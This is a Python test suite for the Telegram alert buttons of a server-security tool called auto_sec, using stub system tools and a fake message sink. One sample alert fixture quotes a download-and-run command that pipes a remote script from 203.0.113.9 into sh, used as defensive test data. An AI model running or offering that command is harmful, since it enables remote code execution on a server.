#!/usr/bin/env python3
"""test_buttons.py - lab tests of auto_sec's buttons (0.9).

Three programs have a part in a button, each with rights of its own, and
each is tested here:
  the sender    auto-sec-detect send: the record of each button, written
                before the alert goes out, and the rows under the message
  the listener  auto-sec-detect listen: who may press, the two taps, the
                order "this account pressed button X"
  the actor     auto-sec-act: what a button does, taken from the record and
                never from the order; with stand-ins for systemctl,
                loginctl, fail2ban-client and sshd that write down how
                they were called
and the split between them: what each one can write, and that the actor
has no network.

No root, no network beyond 127.0.0.1, never the real Telegram: messages go
to tests/detection/fake_telegram.py or to a list in memory. Every test
gets its own lab root; the programs run with --root <lab>, so every path
they read or write and every tool they start is in there. No session is
ended, no service stopped and no address blocked on the machine that runs
the tests.

Usage: python3 test_buttons.py [-v] [TestName ...]
Prints one PASS or FAIL line per test; exit 1 when one fails.
"""
import ast
import base64
import fcntl
import hashlib
import importlib.machinery
import importlib.util
import json
import os
import re
import shutil
import signal
import stat
import struct
import subprocess
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", "..", ".."))
FILES = os.path.join(REPO, "roles", "08-detection", "files")
DETECT = os.path.join(FILES, "auto-sec-detect")
ACT = os.path.join(FILES, "auto-sec-act")
BREAKIN = os.path.join(FILES, "auto-sec-breakin")
FAKE = os.path.join(REPO, "tests", "detection", "fake_telegram.py")
TOKEN = "12345678:TEST-TOKEN-ONLY-for-the-fake-sink"
OWNER = 111111111           # the lab owner's Telegram account; a private chat with the bot has the same number
OTHER = 222222222           # an account that was not named
GROUP = "-1001234567890"    # a group or a channel
T0 = 1795000000.0
QUIET_FP = "SHA256:91kTeUIf2aJCD8UWjmPB35/8mOW3iviwpjZ8Yz+JXR8"
HEADER_PY = "# Written by auto_sec (role 08). auto_sec changes this file only while this line is second."
HEADER = "# Written by auto_sec (role 08). auto_sec changes this file only while this line is first."
LAST = "\n\nButtons work for 24 hours."

sys.dont_write_bytecode = True      # the programs have no .py ending: no cache file next to them


def load_program(name, path):
    loader = importlib.machinery.SourceFileLoader(name, path)
    spec = importlib.util.spec_from_loader(name, loader)
    module = importlib.util.module_from_spec(spec)
    loader.exec_module(module)
    return module


mod = load_program("auto_sec_detect", DETECT)
act = load_program("auto_sec_act", ACT)


def blob(*parts):
    out = b""
    for part in parts:
        out += struct.pack(">I", len(part)) + part
    return out


def made_key(kind, seed, comment=""):
    """A made-up public key line of a type, and the fingerprint ssh-keygen would print for it."""
    if kind == "ssh-rsa":
        raw = blob(b"ssh-rsa", b"\x01\x00\x01", b"\x00" + bytes([seed | 0x80]) * 256)     # (as OpenSSH writes it: no zero byte too many)
    elif kind.startswith("ecdsa-"):
        raw = blob(kind.encode(), b"nistp256", b"\x04" + bytes([seed]) * 64)
    else:
        raw = blob(kind.encode(), bytes([seed]) * 32)
    line = "%s %s%s" % (kind, base64.b64encode(raw).decode(), (" " + comment) if comment else "")
    return line, "SHA256:" + base64.b64encode(hashlib.sha256(raw).digest()).decode().rstrip("=")


# A key whose fingerprint is known from OpenSSH itself (ssh-keygen -lf prints it).
KNOWN_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f lab@example.com"
KNOWN_FP = "SHA256:ZkAslGjFiUHdGf/WUL8rQvkib4PTvQatUV0OUQSncCA"
KEY_A, FP_A = made_key("ssh-ed25519", 21, "intruder@example.com")
KEY_B, FP_B = made_key("ssh-rsa", 22, "deploy@laptop")
KEY_C, FP_C = made_key("ecdsa-sha2-nistp256", 23)

# The stand-ins for the system's tools. Each one writes down how it was called (its name and
# its words, tab between them, one line per call in <lab>/stub/calls) and answers from small
# files in <lab>/stub.
NOTE = """d=$(dirname "$0")
{ printf '%s' "$(basename "$0")"; for a in "$@"; do printf '\\t%s' "$a"; done; printf '\\n'; } >> "$d/calls"
"""
SYSTEMCTL_STUB = """#!/bin/sh
# lab stub: <lab>/stub/states holds "<unit> <state>" (not listed = active); stop makes a unit inactive
""" + NOTE + """[ "$2" = -- ] && { v=$1; shift 2; set -- "$v" "$@"; }
case $1 in
  is-system-running) cat "$d/system" 2>/dev/null || echo running; exit 0 ;;
  is-active)
    st=active
    while read -r u s; do [ "$u" = "$2" ] && st=$s; done < "$d/states"
    echo "$st"; [ "$st" = active ]; exit $? ;;
  stop)
    [ -e "$d/stop-fails" ] && exit 1
    grep -v "^$2 " "$d/states" > "$d/states.new"; echo "$2 inactive" >> "$d/states.new"; mv "$d/states.new" "$d/states"
    exit 0 ;;
esac
exit 1
"""
LOGINCTL_STUB = """#!/bin/sh
# lab stub: <lab>/stub/sessions holds "<id> <account> <leader> <remote host or -> <state>"
""" + NOTE + """[ -e "$d/logind-down" ] && exit 1
case $1 in
  list-sessions)
    while read -r id name leader host state; do printf '%7s 0 %s seat0 pts/0 %s no -\\n' "$id" "$name" "$state"; done < "$d/sessions"
    exit 0 ;;
  show-session)
    while read -r id name leader host state; do
      if [ "$id" = "$2" ]; then
        [ "$host" = - ] && host=
        printf 'Id=%s\\nName=%s\\nLeader=%s\\nRemoteHost=%s\\nState=%s\\n' "$id" "$name" "$leader" "$host" "$state"
        exit 0
      fi
    done < "$d/sessions"
    exit 1 ;;
  terminate-session)
    [ -e "$d/terminate-fails" ] && exit 1
    grep -q "^$2 " "$d/sessions" || exit 1
    grep -v "^$2 " "$d/sessions" > "$d/sessions.new"; mv "$d/sessions.new" "$d/sessions"
    exit 0 ;;
esac
exit 1
"""
FAIL2BAN_STUB = """#!/bin/sh
# lab stub: the jail sshd is active while <lab>/stub/jail is there; blocked addresses are in <lab>/stub/banned
""" + NOTE + """[ -e "$d/jail" ] || { echo "Sorry but the jail 'sshd' does not exist"; exit 255; }
case "$1 $2 $3" in
  "status sshd "*) echo "Status for the jail: sshd"; exit 0 ;;
  "set sshd banip") [ -e "$d/ban-fails" ] && exit 1; echo "$4" >> "$d/banned"; echo 1; exit 0 ;;
  "set sshd unbanip") [ -e "$d/ban-fails" ] && exit 1; grep -vx "$4" "$d/banned" > "$d/banned.new"; mv "$d/banned.new" "$d/banned"; echo 1; exit 0 ;;
esac
exit 2
"""
SSHD_STUB = """#!/bin/sh
# lab stub: `sshd -T` prints <lab>/stub/sshd-T; without that file it fails, like a server whose settings cannot be read
""" + NOTE + """env > "$d/env"
[ "$1" = -T ] && [ -e "$d/sshd-T" ] && { cat "$d/sshd-T"; exit 0; }
exit 255
"""
SLOW_STUB = """#!/bin/sh
exec sleep 20
"""


class Clock:
    def __init__(self):
        self.t = T0

    def __call__(self):
        return self.t


def hhmm(t):
    return time.strftime("%H:%M", time.gmtime(t))


def load(path):
    with open(path, encoding="utf-8") as fh:
        return json.load(fh)


class Lab:
    """One lab root for all three programs: the settings, the queue, the folder of the orders,
    the folders of the programs, the homes with their key files, the stand-in tools."""

    def __init__(self, **conf):
        self.root = tempfile.mkdtemp(prefix="buttons-lab.")
        for d in ("etc/auto-sec", "var/spool/auto-sec/events", "var/spool/auto-sec/orders", "var/lib/auto-sec/detect/listen",
                  "var/lib/auto-sec/act", "stub", "etc/pam.d", "usr/share/pam-configs", "usr/local/sbin", "run/auto-sec",
                  "proc/sys/kernel/random", "root/.ssh", "home/deploy/.ssh", "home/other/.ssh"):
            os.makedirs(os.path.join(self.root, d))
        self.queue = self.path("/var/spool/auto-sec/events")
        self.orders_dir = self.path("/var/spool/auto-sec/orders")
        self.state_dir = self.path("/var/lib/auto-sec/detect")
        self.actions = self.path("/var/lib/auto-sec/detect/actions")
        self.listen = self.path("/var/lib/auto-sec/detect/listen")
        self.own = self.path("/var/lib/auto-sec/act")
        self.conf = {"buttons": "true", "chat": str(OWNER), "users": "", "never_stop": "", "never_lock": "", "block": "true",
                     "api": "", "quiet_keys": QUIET_FP, "quiet_accounts": "auditor", "breakin": "true", "token": TOKEN}
        self.write_conf(**conf)
        for name, body in (("systemctl", SYSTEMCTL_STUB), ("loginctl", LOGINCTL_STUB), ("fail2ban-client", FAIL2BAN_STUB),
                           ("sshd", SSHD_STUB)):
            self.write("/stub/" + name, body, 0o755)
        for name in ("states", "sessions", "calls", "banned", "jail"):
            self.write("/stub/" + name, "")
        self.write("/proc/sys/kernel/random/boot_id", "11111111-2222-3333-4444-555555555555\n")
        # The accounts. The files of the lab belong to whoever runs the tests, so root and deploy
        # have that number here; "other" has a number of its own: its files then belong to
        # "another account".
        me = os.getuid()
        self.write("/etc/passwd", "root:x:%d:%d:root:/root:/bin/bash\ndeploy:x:%d:%d:Deploy:/home/deploy:/bin/bash\n"
                                  "other:x:54321:54321::/home/other:/bin/sh\n" % (me, os.getgid(), me, os.getgid()))
        with open(self.path("/etc/pam.d/common-session"), "w") as fh:
            fh.write("session\trequired\tpam_unix.so \n" + mod.PAM_LINE + "\n")
        with open(self.path("/usr/share/pam-configs/auto-sec-login-alert"), "w") as fh:
            fh.write(mod.PROFILE_HEADER + "\nName: x\n")
        self.write("/usr/local/sbin/auto-sec-login-hook", "#!/bin/sh\nexit 0\n", 0o700)
        mod.ROOT = act.ROOT = self.root
        self.clock = Clock()
        self.sent, self.seen, self.answers, self.n = [], [], [], 0
        self.calls, self.replies = [], {}
        self.read_to = 0

    def close(self):
        mod.ROOT = act.ROOT = ""
        act.DEADLINE[0] = float("inf")
        subprocess.run(["chmod", "-R", "u+rwX", self.root], check=False)
        shutil.rmtree(self.root, ignore_errors=True)

    def path(self, name):
        return self.root + name

    def write(self, name, data, mode=None):
        full = self.path(name)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "wb") as fh:
            fh.write(data if isinstance(data, bytes) else data.encode())
        if mode is not None:
            os.chmod(full, mode)
        return full

    def read(self, name):
        with open(self.path(name), "rb") as fh:
            return fh.read()

    def write_conf(self, **more):
        """detect.conf. A value of None leaves the line out (buttons=None: the settings of 0.8)."""
        self.conf.update(more)
        c = self.conf
        lines = ["[detect]", "host_label = lab-host", "telegram_bot_token = " + c["token"], "telegram_chat_id = " + c["chat"],
                 "quiet_accounts = " + c["quiet_accounts"], "quiet_ssh_keys = " + c["quiet_keys"], "alive_time = 09:00",
                 "login_hook = true"]
        for key, name in (("breakin", "breakin"), ("buttons", "buttons"), ("users", "button_users"),
                          ("never_stop", "never_stop"), ("never_lock", "never_lock"), ("block", "block"), ("api", "api_base")):
            if c[key] is not None and not (key == "api" and not c[key]):
                lines.append("%s = %s" % (name, c[key]))
        self.write("/etc/auto-sec/detect.conf", "\n".join(lines) + "\n", 0o600)

    # ---- the sender
    def fake_send(self, text, markup=None):
        # what is on the disk at the moment of the send: code -> the message id in its record
        self.seen.append({code: rec.get("msg") for code, rec in self.records().items()})
        if self.answers:
            ans = self.answers.pop(0)
            if ans is not True:
                return False, ans
        self.n += 1
        self.sent.append((text, markup))
        return True, self.n

    def sender(self):
        return mod.Sender(mod.load_conf(), now=self.clock, send=self.fake_send)

    def texts(self):
        return [text for text, _markup in self.sent]

    def rows(self, n=-1):
        """The buttons of a message that was sent: [(label, data)], or None when it had none."""
        markup = self.sent[n][1]
        if markup is None:
            return None
        assert list(markup) == ["inline_keyboard"], markup
        assert all(len(row) == 1 and sorted(row[0]) == ["callback_data", "text"] for row in markup["inline_keyboard"]), markup
        return [(row[0]["text"], row[0]["callback_data"]) for row in markup["inline_keyboard"]]

    def records(self):
        out = {}
        if os.path.isdir(self.actions):
            for name in sorted(os.listdir(self.actions)):
                if name.endswith(".json"):
                    out[name[:-5]] = load(os.path.join(self.actions, name))
        return out

    def hook(self, svc, user, app, ruser="", tty="", rhost="", ruid="", complete=True):
        """An event file exactly as the login hook writes it."""
        self.n_ev = getattr(self, "n_ev", 0) + 1
        path = os.path.join(self.queue, "h.aaaaaaaa-%04d.ev" % self.n_ev)
        raw = b"v=1\0src=hook\0" + b"".join(("%s=%s" % (k, v)).encode() + b"\0" for k, v in (
            ("svc", svc), ("user", user), ("ruser", ruser), ("tty", tty), ("rhost", rhost), ("app", app), ("ruid", ruid),
            ("ses", "4294967295"), ("auid", "4294967295")))
        with open(path, "wb") as fh:
            fh.write(raw + (b"end=1\0" if complete else b""))
        os.utime(path, (self.clock.t, self.clock.t))

    def journal(self, kind, app, **fields):
        f = {"src": "journal", "kind": kind, "app": app, "ts": str(int(self.clock.t))}
        f.update(fields)
        assert mod.write_event("j", f)

    def ssh(self, pid, user="root", rhost="203.0.113.5", method="password", fp="", keytype=""):
        """One SSH login, seen by both sensors."""
        self.hook("sshd", user, str(pid), tty="ssh", rhost=rhost)
        self.journal("accepted", str(pid), svc="sshd", user=user, method=method, rhost=rhost, fp=fp, keytype=keytype)

    def console(self, pid, user="root", tty="/dev/tty1"):
        self.hook("login", user, str(pid), tty=tty)
        self.journal("login_line", str(pid), svc="login", user=user, tty=tty)

    def notice(self, tag, text, short="", raw=None, **fields):
        """A notice file as the break-in watcher puts it into the queue (hint fields after ts)."""
        self.n_nt = getattr(self, "n_nt", 0) + 1
        path = os.path.join(self.queue, "n.cccccccc-%04d.ev" % self.n_nt)
        if raw is None:
            f = {"src": "notice", "kind": "breakin", "tag": tag, "ts": str(int(self.clock.t))}
            f.update(fields)
            f.update({"short": short, "text": text})
            raw = b"v=1\0" + b"".join(("%s=%s" % (k, v)).encode("utf-8") + b"\0" for k, v in f.items() if v is not None) + b"end=1\0"
        with open(path, "wb") as fh:
            fh.write(raw)
        os.utime(path, (self.clock.t, self.clock.t))
        return path

    def step(self, s, seconds=0.0):
        self.clock.t += seconds
        s.scan()
        s.ripe()
        s.flush()

    def drain(self, s, seconds, tick=0.5):
        end = self.clock.t + seconds
        self.step(s)
        while self.clock.t < end:
            self.step(s, tick)

    # ---- the listener
    def record(self, kind="not_me", code=None, **more):
        """An action record as the sender writes it. Returns its code."""
        code = code or os.urandom(16).hex()
        now = int(self.clock.t)
        rec = {"v": 1, "code": code, "kind": kind, "t": now - 60, "made": now, "expires": now + 86400, "msg": 4711, "row": 0,
               "label": {"not_me": "Not me", "stop_unit": "Stop web.service", "lock_key": "Lock this key"}[kind],
               "about": {"not_me": "the SSH login of root from 203.0.113.5 (%s UTC)" % hhmm(now - 60),
                         "stop_unit": "the service web.service", "lock_key": "the SSH key %s of root" % FP_A}[kind],
               "user": "", "pid": 0, "ses": "", "rhost": "", "method": "", "fp": "", "unit": ""}
        rec.update({"not_me": {"user": "root", "pid": 4101, "rhost": "203.0.113.5", "method": "password"},
                    "stop_unit": {"unit": "web.service"}, "lock_key": {"user": "root", "fp": FP_A}}[kind])
        rec.update(more)
        os.makedirs(self.actions, exist_ok=True)
        with open(os.path.join(self.actions, code + ".json"), "w", encoding="utf-8") as fh:
            json.dump(rec, fh)
        return code

    def fake_call(self, method, payload, timeout=0, most=65536):
        self.calls.append((method, payload))
        waiting = self.replies.get(method)
        if waiting:
            return waiting.pop(0)
        return (True, []) if method == "getUpdates" else (True, True)

    def listener(self):
        return mod.Listener(mod.load_conf(), now=self.clock, call=self.fake_call)

    def update(self, data, who=OWNER, mid=4711, chat=None, name="Alex"):
        """One press of a button, as Telegram hands it to the bot."""
        self.uid = getattr(self, "uid", 100) + 1
        return {"update_id": self.uid, "callback_query": {
            "id": "q%d" % self.uid, "from": {"id": who, "is_bot": False, "first_name": name}, "chat_instance": "1",
            "message": {"message_id": mid, "date": 1, "chat": {"id": int(self.conf["chat"]) if chat is None else chat},
                        "text": "an alert"}, "data": data}}

    def press(self, lis, data, **more):
        """Hand one press to the listener. Returns what it told Telegram: ([(answer, as an alert)], [keyboard])."""
        before = len(self.calls)
        lis.handle(self.update(data, **more))
        new = self.calls[before:]
        assert all(m in ("answerCallbackQuery", "editMessageReplyMarkup") for m, _p in new), new
        return ([(p["text"], p["show_alert"]) for m, p in new if m == "answerCallbackQuery"],
                [[(row[0]["text"], row[0]["callback_data"]) for row in p["reply_markup"]["inline_keyboard"]]
                 for m, p in new if m == "editMessageReplyMarkup"])

    def orders(self):
        """The orders that wait: [(file name, bytes)]."""
        out = []
        for name in sorted(os.listdir(self.orders_dir)):
            with open(os.path.join(self.orders_dir, name), "rb") as fh:
                out.append((name, fh.read()))
        return out

    # ---- the actor
    def order(self, code, by=OWNER, name="Alex", ts=None, raw=None, ident=None):
        """An order as the listener writes it."""
        self.n_ord = getattr(self, "n_ord", 0) + 1
        ident = ident or "%013d-%012x" % (int(time.time() * 1000), self.n_ord)
        if raw is None:
            pairs = (("code", code), ("by", by), ("name", name), ("ts", int(time.time() if ts is None else ts)))
            raw = b"v=1\0" + b"".join(("%s=%s" % pair).encode() + b"\0" for pair in pairs) + b"end=1\0"
        path = os.path.join(self.orders_dir, "o.%s.ord" % ident)
        with open(path, "wb") as fh:
            fh.write(raw)
        os.chmod(path, 0o600)
        return path

    def act(self, *args, timeout=120):
        return subprocess.run([sys.executable, "-I", ACT, "--root", self.root] + list(args), capture_output=True, text=True,
                              timeout=timeout)

    def tools(self):
        """How the stand-in tools were called since the last look: one list of words per call."""
        with open(self.path("/stub/calls"), encoding="utf-8") as fh:
            lines = fh.read().split("\n")[:-1]
        new, self.read_to = lines[self.read_to:], len(lines)
        return [line.split("\t") for line in new]

    def results(self):
        """The results the actor put into the queue, taken out: [(short, text)]. Each one is read
        with the sender's own reader."""
        out = []
        for name in sorted(os.listdir(self.queue)):
            full = os.path.join(self.queue, name)
            assert mod.EVENT_NAME.match(name) and name.startswith("n."), name
            assert stat.S_IMODE(os.stat(full).st_mode) == 0o600, name
            fields, complete, _mtime = mod.parse_event(full)
            assert complete and (fields["src"], fields["kind"], fields["tag"]) == ("notice", "breakin", "act"), fields
            assert sorted(fields) == ["end", "kind", "short", "src", "tag", "text", "ts", "v"], sorted(fields)
            out.append((fields["short"], fields["text"]))
            os.unlink(full)
        return out

    def done_log(self):
        try:
            return self.read("/var/lib/auto-sec/act/done.log").decode().split("\n")[:-1]
        except OSError:
            return []

    def session(self, ident, name="root", leader=4101, host="203.0.113.5", state="active"):
        with open(self.path("/stub/sessions"), "a") as fh:
            fh.write("%s %s %d %s %s\n" % (ident, name, leader, host or "-", state))

    def sessions(self):
        return [line.split()[0] for line in self.read("/stub/sessions").decode().split("\n") if line]

    def logins(self, *entries):
        """logins.json as the sender writes it: (pid, account, address, method, fingerprint, quiet)."""
        now = int(time.time())
        mod.write_json(os.path.join(self.state_dir, "logins.json"), {"v": 1, "logins": [
            {"t": now - 60, "pid": pid, "user": user, "rhost": rhost, "method": method, "fp": fp, "quiet": quiet}
            for pid, user, rhost, method, fp, quiet in entries]})

    def tree(self):
        """Every file and folder of the lab with its size and its time, to see what a program changed."""
        out = {}
        for base, dirs, files in os.walk(self.root):
            for name in dirs + files:
                full = os.path.join(base, name)
                st = os.lstat(full)
                out[full[len(self.root):]] = (stat.S_IFMT(st.st_mode), st.st_size if not stat.S_ISDIR(st.st_mode) else 0,
                                              st.st_mtime_ns if not stat.S_ISDIR(st.st_mode) else 0)
        return out


class Base(unittest.TestCase):
    conf = {}

    def setUp(self):
        self.lab = Lab(**self.conf)
        self.addCleanup(self.lab.close)

    def one_code(self):
        """The code of the one record that is there."""
        recs = self.lab.records()
        self.assertEqual(len(recs), 1, sorted(recs))
        return list(recs)[0]


EXEC_TEXT = """The service web.service started a command line:
- sh -c "id; curl -s http://203.0.113.9/x.sh | sh"
started by: node
time: 2026-12-03 14:02:11 UTC (15:02:11 CET server time)
A network service that starts a command line is what a break-in through a hole looks like.
If this was not a deploy or a change of yours, look at the server now."""
EXEC_SHORT = "14:02 UTC break-in sign: web.service started sh"
PLACE_TEXT = """Something changed in a place intruders use to come back:
- A new SSH key can log in as root: ED25519 %s (comment: intruder@example.com) in /root/.ssh/authorized_keys
seen: 2026-12-03 14:03:40 UTC (15:03:40 CET server time) (changed within the last minute)
If this was not you, look at the server now.""" % FP_A
PLACE_SHORT = "14:03 UTC place: a new SSH key for root"
RECON_TEXT = """The SSH login of root from 203.0.113.5 is looking around:
9 inspection commands in 40 seconds (id, uname, ps, ss, find, ...)
time: 2026-12-03 14:05:02 UTC (15:05:02 CET server time)
Someone who just got in often does this first. If this login was you, all is well."""
RECON_SHORT = "14:05 UTC root from 203.0.113.5 is looking around"
INFO_TEXT = "Break-in alerts: the learning time is over (7 days)."
INFO_SHORT = "09:12 UTC break-in alerts: the learning time is over"


def scenario(lab, s):
    """A day in the life of the sender: logins through every door, a burst, every kind of notice
    with the watcher's hint, the daily message. Returns nothing: what was sent is in lab.sent."""
    lab.ssh(4101)                                                              # root, a password
    lab.drain(s, 3)
    lab.ssh(4102, user="deploy", method="publickey", fp=FP_B, keytype="RSA")   # a key that is not quiet
    lab.drain(s, 3)
    lab.ssh(4103, method="publickey", fp=QUIET_FP, keytype="ED25519")          # a quiet key: no message
    lab.console(281)
    lab.drain(s, 3)
    for i in range(6):                                                         # a burst: one message
        lab.ssh(4200 + i, rhost="203.0.113.%d" % (10 + i))
    lab.hook("su", "root", "5200", ruser="deploy", tty="pts/0", ruid="1000")
    lab.journal("pam_open", "5200", svc="su", user="root", ruser="deploy", byuid="1000")
    lab.drain(s, 4)
    lab.hook("sshd", "root", "4140", rhost="203.0.113.5")                      # sshd's line comes late
    lab.drain(s, 3)
    lab.journal("accepted", "4140", svc="sshd", user="root", method="publickey", rhost="203.0.113.5", fp=FP_A, keytype="ED25519")
    lab.drain(s, 4)
    lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit="web.service")
    lab.notice("place", PLACE_TEXT, PLACE_SHORT, act="lock_key", user="root", fp=FP_A)
    lab.notice("recon", RECON_TEXT, RECON_SHORT, act="not_me", user="root", ses="12", app="4101")
    lab.notice("info", INFO_TEXT, INFO_SHORT)
    lab.drain(s, 8)
    assert mod.write_event("n", {"src": "notice", "kind": "alive"})
    lab.drain(s, 3)


class TestSender(Base):
    def test_buttons_off_nothing_changes(self):
        """buttons = false, or no such line at all: the messages of 0.8.1 byte for byte, no record, no list of logins, no new field"""
        got = {}
        for value in (None, "false", "no", "", "true"):
            lab = Lab(buttons=value)
            self.addCleanup(lab.close)
            mod.ROOT = lab.root
            s = lab.sender()
            # A new sender takes the start of its day from the machine's clock, not from the lab's,
            # and the daily message says it ("Since ..."). The five labs are made one after the
            # other: a second that ends between two of them is no difference in the settings.
            s.state["day_from"] = T0
            if value != "true":
                self.assertFalse(mod.load_conf()["buttons"])
                # a send that takes the text and nothing else, as in 0.8: a second value would be an error
                s.send = (lambda lab: lambda text: lab.fake_send(text))(lab)
            scenario(lab, s)
            s.save()
            got[value] = lab.texts()
            if value == "true":
                continue
            self.assertEqual([m for _t, m in lab.sent], [None] * len(lab.sent))
            self.assertFalse(os.path.exists(lab.actions))
            self.assertFalse(os.path.exists(os.path.join(lab.state_dir, "logins.json")))
            state = lab.read("/var/lib/auto-sec/detect/state.json").decode()
            for word in ('"pid"', '"code"', '"act"'):
                self.assertNotIn(word, state)
        mod.ROOT = self.lab.root
        off = got[None]
        self.assertEqual(len(off), 11)
        for value in ("false", "no", ""):
            self.assertEqual(got[value], off, value)
        # The texts themselves, as 0.8.1 writes them (each one whole).
        self.assertEqual(off[0], "auto_sec login alert: lab-host\nroot logged in over SSH with a PASSWORD\nfrom: 203.0.113.5\n"
                                 "time: %s\nseen by: login hook and journal" % mod.both_times(T0))
        self.assertTrue(off[3].startswith("auto_sec login alerts: lab-host (7 logins)\n"), off[3])
        self.assertIn("key or password not known", off[4])
        self.assertTrue(off[5].startswith("auto_sec login alert: lab-host\nMore on the SSH login of root: root logged in over SSH "
                                          "with a key (ED25519 %s)\n" % FP_A), off[5])
        self.assertEqual(off[6], "auto_sec break-in alert: lab-host\n" + EXEC_TEXT)
        self.assertEqual(off[7], "auto_sec break-in alert: lab-host\n" + PLACE_TEXT)
        self.assertEqual(off[8], "auto_sec alert: lab-host\n" + RECON_TEXT)
        self.assertEqual(off[9], "auto_sec: lab-host\n" + INFO_TEXT)
        self.assertEqual(off[10].split("\n")[0], "auto_sec alive: lab-host")
        self.assertEqual(off[10].split("\n")[2], "Since %s:" % mod.stamp(T0))
        self.assertNotIn("button", "\n".join(off).lower())
        # And with buttons on the same messages come, each with its text of 0.8.1: only the last
        # line and the daily message's own line are new.
        on = got["true"]
        self.assertEqual(len(on), 11)
        for i, text in enumerate(off):
            if i == 10:
                self.assertEqual(on[i].split("\n"), text.split("\n")[:-1] + [
                    "- buttons pressed: 0; presses that were refused: 0", text.split("\n")[-1]])
            elif i in (5, 9):
                self.assertEqual(on[i], text, i)                               # "More on the SSH login"; a note
            else:
                self.assertEqual(on[i], text + LAST, i)

    def test_the_request_to_telegram_without_buttons_is_the_one_of_0_8(self):
        """tg_send without buttons: the same bytes go to Telegram as in 0.8.1; with buttons one field more"""
        self.lab.write_conf(api="http://127.0.0.1:65000")
        conf = mod.load_conf()
        seen = []
        real = mod.urllib.request.Request

        def spy(url, data=None, headers=None):
            seen.append((url, data, headers))
            raise ValueError("not sent")
        mod.urllib.request.Request = spy
        try:
            self.assertEqual(mod.tg_send(conf, "hello"), (False, {"error": "ValueError", "retry": 0}))
            mod.tg_send(conf, "hello", {"inline_keyboard": [[{"text": "Not me", "callback_data": "a:" + "0" * 32}]]})
        finally:
            mod.urllib.request.Request = real
        self.assertEqual(seen[0], ("http://127.0.0.1:65000/bot%s/sendMessage" % TOKEN,
                                   b'{"chat_id": "111111111", "text": "hello", "disable_web_page_preview": true}',
                                   {"Content-Type": "application/json", "User-Agent": "auto_sec-detect"}))
        self.assertEqual(seen[1][1], b'{"chat_id": "111111111", "text": "hello", "disable_web_page_preview": true, '
                                     b'"reply_markup": {"inline_keyboard": [[{"text": "Not me", "callback_data": "a:'
                                     + b"0" * 32 + b'"}]]}}')
        self.assertEqual(mod.tg_send(None, "x"), (False, {"error": "not configured", "retry": 0}))

    def test_an_ssh_login_gets_not_me_and_its_record(self):
        """an SSH login: one button "Not me", the last line, and a record with what the button would do"""
        s = self.lab.sender()
        self.lab.ssh(4101, method="publickey", fp=FP_A, keytype="ED25519")
        t = self.lab.clock.t
        self.lab.step(s)
        code = self.one_code()
        self.assertRegex(code, r"^[0-9a-f]{32}$")
        self.assertEqual(self.lab.sent, [(
            "auto_sec login alert: lab-host\nroot logged in over SSH with a key (ED25519 %s)\nfrom: 203.0.113.5\ntime: %s\n"
            "seen by: login hook and journal\n\nButtons work for 24 hours." % (FP_A, mod.both_times(t)),
            {"inline_keyboard": [[{"text": "Not me", "callback_data": "a:" + code}]]})])
        self.assertEqual(self.lab.records()[code], {
            "v": 1, "code": code, "kind": "not_me", "t": int(t), "made": int(t), "expires": int(t) + 86400, "label": "Not me",
            "about": "the SSH login of root from 203.0.113.5 (%s UTC)" % hhmm(t), "msg": 1, "row": 0, "user": "root",
            "pid": 4101, "ses": "", "rhost": "203.0.113.5", "method": "publickey", "fp": FP_A, "unit": ""})
        # root only: the folder 0700, the record 0600
        self.assertEqual(stat.S_IMODE(os.stat(self.lab.actions).st_mode), 0o700)
        self.assertEqual(stat.S_IMODE(os.stat(os.path.join(self.lab.actions, code + ".json")).st_mode), 0o600)
        self.assertEqual(len("a:" + code), 34)                 # Telegram takes 64 bytes of data in a button
        # the record was there before the message went out, and had no message id yet
        self.assertEqual(self.lab.seen, [{code: 0}])
        # a console login: its session is all the button would end
        self.lab.console(281, user="deploy", tty="/dev/ttyS0")
        self.lab.drain(s, 3)
        self.assertEqual(self.lab.rows(), [("Not me", "a:" + [c for c in self.lab.records() if c != code][0])])
        rec = [r for c, r in self.lab.records().items() if c != code][0]
        self.assertEqual((rec["kind"], rec["user"], rec["pid"], rec["method"], rec["fp"], rec["rhost"], rec["about"], rec["msg"]),
                         ("not_me", "deploy", 281, "console", "", "", "the console login of deploy (%s UTC)" % hhmm(rec["t"]), 2))
        self.assertTrue(self.lab.texts()[1].endswith("seen by: login hook and journal" + LAST))

    def test_which_logins_get_a_button(self):
        """no button: su, sudo, Webmin, a door nobody knows, a damaged or odd record, a login without a process id, an account name that is no plain name, the follow-up"""
        s = self.lab.sender()
        lab = self.lab
        lab.hook("su", "root", "5200", ruser="deploy", tty="pts/0", ruid="1000")
        lab.journal("pam_open", "5200", svc="su", user="root", ruser="deploy", byuid="1000")
        lab.drain(s, 3)
        lab.journal("sudo_cmd", "5310", svc="sudo", ruser="deploy", user="root", tty="pts/0", cmd="/bin/bash")
        lab.drain(s, 3)
        lab.hook("webmin", "root", "6400", tty="10000", rhost="198.51.100.7")
        lab.journal("web_login", "6401", svc="webmin", user="root", rhost="198.51.100.7")
        lab.drain(s, 3)
        lab.hook("cockpit", "root", "7000", rhost="198.51.100.7")
        lab.drain(s, 3)
        lab.hook("sshd", "root", "4160", rhost="203.0.113.5", complete=False)          # a damaged record
        lab.drain(s, 8)
        lab.journal("sudo_cmd", "5313", svc="sudo", ruser="deploy", user="root", odd="1")
        lab.drain(s, 3)
        lab.hook("sshd", "root", "not-a-number", rhost="203.0.113.5")                  # no process id to find a session by
        lab.drain(s, 4)
        lab.ssh(4170, user="Odd Name")                                                 # not a name an account can have
        lab.drain(s, 4)
        self.assertEqual(len(lab.sent), 8)
        self.assertEqual([m for _t, m in lab.sent], [None] * 8)
        self.assertNotIn("Buttons work", "\n".join(lab.texts()))
        self.assertEqual(lab.records(), {})
        # sshd's line comes late: the first message has the button, the follow-up has none
        lab.hook("sshd", "root", "4140", rhost="203.0.113.5")
        lab.drain(s, 3)
        code = self.one_code()
        self.assertEqual((lab.rows(), lab.records()[code]["method"], lab.records()[code]["fp"]), ([("Not me", "a:" + code)], "", ""))
        lab.journal("accepted", "4140", svc="sshd", user="root", method="publickey", rhost="203.0.113.5", fp=FP_A, keytype="ED25519")
        lab.drain(s, 4)
        self.assertIn("More on the SSH login of root", lab.texts()[-1])
